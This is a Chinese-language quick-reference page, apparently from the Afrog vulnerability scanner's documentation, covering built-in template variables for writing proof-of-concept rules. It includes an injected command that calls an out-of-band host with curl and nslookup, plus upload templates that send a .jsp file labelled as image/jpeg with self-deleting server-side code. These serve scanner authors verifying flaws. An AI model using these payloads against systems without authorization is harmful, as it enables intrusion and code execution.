# 内置便捷变量与 Helper 速查

这页专门汇总 Afrog 里“可以直接拿来用”的高频便捷能力，适合快速查阅。

适合优先记住的三类能力：

- OOB 变量：`{{oob.DNS}}`、`{{oob.HTTP}}`
- 文件上传默认变量：`{{rboundary}}`、`{{rfilename}}`、`{{rbody}}`
- 自删除验证 Helper：`{{jspDelete(rbody)}}`、`{{phpDelete(rbody)}}`、`{{aspxDelete(rbody)}}`、`{{aspDelete(rbody)}}`

## 1. OOB 变量

当 PoC 需要 DNS / HTTP 回连验证时，可以直接在 `set`、`headers`、`body` 中使用：

```yaml
rules:
  r0:
    request:
      method: POST
      path: /vuln
      headers:
        Content-Type: application/json
      body: |
        {"cmd":"curl -s {{oob.HTTP}} || nslookup {{oob.DNS}}"}
    expression: response.status == 200
```

使用建议：

- `{{oob.DNS}}`：适合 DNS 回连、XXE、JNDI、模板注入等场景
- `{{oob.HTTP}}`：适合需要 HTTP 访问链路的场景
- 不需要在 `set:` 中手动初始化 `oob`
- 需要做真正回连判定时，再配合 `oobCheck(protocol, timeout)` 使用

## 2. 文件上传默认变量

文件上传 PoC 里，下面三类随机变量现在可以直接使用，无需再在 `set` 中重复声明：

- `{{rboundary}}`：默认 8 位随机小写字母，适合 multipart `boundary`
- `{{rfilename}}`：默认 6 位随机小写字母，适合作为上传文件名基础部分
- `{{rbody}}`：默认 10 位随机小写字母，适合作为验证标记串

以前常见写法：

```yaml
set:
  rboundary: randomLowercase(8)
  rfilename: randomLowercase(6)
  rbody: randomLowercase(10)
```

现在可以直接省略：

```yaml
rules:
  r0:
    request:
      method: POST
      path: /upload
      headers:
        Content-Type: multipart/form-data; boundary=----{{rboundary}}
      body: |
        ------{{rboundary}}
        Content-Disposition: form-data; name="file"; filename="{{rfilename}}.jsp"
        Content-Type: image/jpeg

        hello-{{rbody}}
        ------{{rboundary}}--
    expression: response.status == 200
```

兼容规则：

- 如果你自己在 `set` 中显式声明了同名变量，仍然以 `set` 为准
- 如果你没有声明，引擎会自动注入默认值
- 同一个 `target × poc` 执行周期内，这些值保持一致，方便上传和验证两步共用

## 3. 自删除验证 Helper

很多文件上传 PoC 里，经常会写这种“输出随机标记并删除自身”的验证文件内容。

例如 JSP：

```jsp
<%out.println("marker");new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
```

现在可以直接写成：

```yaml
rules:
  r0:
    request:
      method: POST
      path: /upload
      headers:
        Content-Type: multipart/form-data; boundary=----{{rboundary}}
      body: |
        ------{{rboundary}}
        Content-Disposition: form-data; name="file"; filename="{{rfilename}}.jsp"
        Content-Type: image/jpeg

        {{jspDelete(rbody)}}
        ------{{rboundary}}--
    expression: response.status == 200
```

目前支持：

- `jspDelete(rbody)`：输出 `rbody`，然后删除当前 JSP 文件
- `phpDelete(rbody)`：输出 `rbody`，然后删除当前 PHP 文件
- `aspxDelete(rbody)`：输出 `rbody`，然后删除当前 ASPX 文件
- `aspDelete(rbody)`：输出 `rbody`，然后删除当前 ASP 文件

设计原则：

- `rbody` 只负责“随机标记”
- `xxxDelete(...)` 只负责“生成对应语言的自删除验证文件内容”
- 仍然保留完全原生的 `body` 写法，不强制你使用这些 Helper

什么时候适合用：

- 文件上传漏洞验证
- 临时验证文件希望执行后自动清理
- 想减少 JSP / PHP / ASPX / ASP 自删除代码的重复粘贴

什么时候不建议用：

- 需要完全自定义文件内容
- 需要复杂逻辑、命令执行链或混淆绕过
- 目标场景的删除逻辑需要你自己手工控制

## 4. 一句话记忆

- 回连验证优先想到 `{{oob.DNS}}` / `{{oob.HTTP}}`
- 文件上传模板优先想到 `{{rboundary}}` / `{{rfilename}}` / `{{rbody}}`
- 自删除验证文件优先想到 `{{jspDelete(rbody)}}` 这一类 Helper

## 5. 相关文档

- [Afrog-PoC-规则编写权威指南](Afrog-PoC-规则编写权威指南)
- [OOB 体系大升级：新版写法与证据教程（v3.3.9）](OOB-体系大升级：新版写法与证据教程（v3.3.9）)
- [Afrog-PoC-内置函数](Afrog-PoC-内置函数)
